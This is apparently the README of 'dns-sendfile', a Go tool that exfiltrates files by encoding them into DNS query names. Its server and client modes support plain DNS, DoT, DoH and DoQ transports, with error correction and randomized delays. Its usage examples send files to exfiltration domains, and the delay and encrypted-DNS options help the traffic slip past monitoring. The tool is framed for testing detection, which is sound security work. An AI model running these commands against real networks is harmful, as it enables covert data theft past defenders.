# dns-sendfile

DNS exfiltration tool: send files over DNS queries (client) and receive them on a DNS server. Uses Base32-encoded labels, FEC (Reed-Solomon), and optional delay for testing DNS exfiltration on test platforms.

## Modes

- **Server** (`--server`): Run as a DNS server on UDP/53 and TCP/53 (or `--port`). Receives exfil streams from query names and writes reassembled files to `--outdir`.
- **Client** (default): Read a file, FEC-encode it, and send it as DNS queries under `--domain`. Uses `--dns-server` if set; otherwise uses the system resolver API (the OS generates and sends the DNS packets).

## Server

```text
--server         enable server mode
--outdir DIR     directory to write received files (default: .)
--port N         port to listen on (default: 53)
--serve-dot      also serve DNS over TLS (DoT) on --dot-port; requires --tls-cert and --tls-key
--serve-doh      also serve DNS over HTTPS (DoH) on --doh-port
--serve-doq      also serve DNS over QUIC (DoQ) on --doq-port; requires --tls-cert and --tls-key
--dot-port N     DoT listen port (default: 853)
--doh-port N     DoH listen port (default: 8443)
--doq-port N     DoQ listen port (default: 8853)
--tls-cert FILE  TLS certificate file (for DoT/DoH/DoQ)
--tls-key FILE   TLS key file (for DoT/DoH/DoQ)
--loglevel       data|debug|info|warn|critical (default: info)
```

- Responds to A, AAAA, TXT, CNAME with random answers.
- Overwrites existing files only if they are regular files (not directories or symlinks).
- Rejects filenames containing `..` or path separators.

## Client

```text
--transport T    udp, tcp, dot, doh, or doq (default: udp)
--dns-server A   DNS server hostname or IP (for doh: URL when transport is doh)
--doh-url URL   DoH URL (e.g. https://host/dns-query); used when transport is doh
--domain DOMAIN domain to append to queries (e.g. exfil.example.com)
--file PATH     file to send
--fileid ID     optional transfer ID; default: random 16-char alphanumeric
--port N        DNS server port (default: 53; 853 for dot, 8853 for doq)
--ip4           force IPv4
--ip6           force IPv6
--insecure      skip TLS certificate verification (testing only)
--min-delay MS  min delay between packets (default: 0)
--max-delay MS  max delay between packets (default: 100)
--redundancy K  FEC parity chunks (default: 2)
--labels X      Base32 payload labels per query (default: 1)
--loglevel      data|debug|info|warn|critical (default: info)
```

- Transport: **udp** (default) or **tcp** use plain DNS; **dot** (DNS over TLS, port 853), **doh** (DNS over HTTPS, use `--doh-url` or `--dns-server` as URL), **doq** (DNS over QUIC, port 8853). When transport is udp and `--dns-server` is omitted, the system resolver API is used. For dot/doq use `--insecure` to skip certificate verification (testing only).
- Delay: random delay between each packet in [min-delay, max-delay] ms.

## Protocol (wire)

Query name: `label1.label2....labelX.seqno.fileid.domain`

- **seqno 0**: Header (start sentinel + filename, N, K, total size).
- **seqno 1..N+K**: Data and parity shards (FEC).
- **seqno 4294967295** (max uint32): Tail (end sentinel ENDOFFILE + CRC32 checksum).

Logs go to stdout. Use `--loglevel debug` for packet-level detail, `warn` for CRC failures, `critical` for fatal errors.

## Build and run

```bash
go build -o dns-sendfile .
```

**Static binary**: To build a statically linked executable (no dependency on the system C library), disable cgo:

```bash
CGO_ENABLED=0 go build -o dns-sendfile .
```

This works with all client modes, including the system resolver (Go’s pure Go resolver is used and still reads `/etc/resolv.conf`).

To run the server on port 53 / 80 without root, set the `CAP_NET_BIND_SERVICE` capability on the binary (e.g. `sudo setcap cap_net_bind_service=+ep ./dns-sendfile`).

## Development (pre-commit)

The project uses [prek](https://prek.j178.dev/) with `.pre-commit-config.yaml` to run **go fmt**, **go vet**, and **staticcheck** before each commit.

1. Install [prek](https://prek.j178.dev/installation/) and ensure `staticcheck` is on your PATH (e.g. `go install honnef.co/go/tools/cmd/staticcheck@latest`).
2. Install the git hooks: `prek install -f`
3. Hooks run automatically on `git commit`. To run manually: `prek run` or `prek run --all-files`

The config is compatible with the standard [pre-commit](https://pre-commit.com/) framework; you can use `pre-commit` instead of `prek` if you prefer.

## Getting a Let's Encrypt certificate

DoT, DoH, and DoQ use **name-based certificates**: point a hostname (e.g. `dot.example.com`) at your server and obtain a certificate for that name. The built-in ACME client obtains certificates from Let's Encrypt via HTTP-01.

1. Ensure the hostname has an A/AAAA record pointing to your server and that **port 80** is reachable from the internet (Let's Encrypt will HTTP GET the challenge).
2. Run obtain-cert once (and again before expiry for renewal):

```bash
./dns-sendfile --obtain-cert --acme-domain dot.example.com --tls-cert /path/to/cert.pem --tls-key /path/to/key.pem
```

Optional: `--acme-account-key /path/to/account.key` to persist the ACME account key (created if missing); `--acme-url https://acme-staging-v02.api.letsencrypt.org/directory` for staging; `--acme-port 80` (default).

3. Start the server with the issued cert:

```bash
./dns-sendfile --server --domain exfil.example.com --serve-dot --tls-cert /path/to/cert.pem --tls-key /path/to/key.pem
```

**Renewal**: Re-run the same `--obtain-cert` command periodically (e.g. every 60 days via cron or a systemd timer). It overwrites the cert and key files; restart the server to load the new cert.

**Server**:

```bash
mkdir /tmp/out
# Requires setcap or to be run as root.
./dns-sendfile --server --outdir /tmp/out --port 53
# Doesnt require privileges.
./dns-sendfile --server --outdir /tmp/out --port 12345
```

**Client** (UDP, explicit DNS server):

```bash
./dns-sendfile --dns-server 127.0.0.1 --domain test.local --file /path/to/file --port 12345
```

**Client** (DoT, DNS over TLS):

```bash
./dns-sendfile --transport dot --dns-server 127.0.0.1 --domain test.local --file /path/to/file --port 853 --insecure
```

**Client** (DoH, DNS over HTTPS):

```bash
./dns-sendfile --transport doh --doh-url https://doh.example.com/dns-query --domain test.local --file /path/to/file
```

**Client** (DoQ, DNS over QUIC):

```bash
./dns-sendfile --transport doq --dns-server 127.0.0.1 --domain test.local --file /path/to/file --port 8853 --insecure
```

**Client** (using system resolver):

```bash
./dns-sendfile --domain test.local --file /path/to/file
```

## License

See repository.
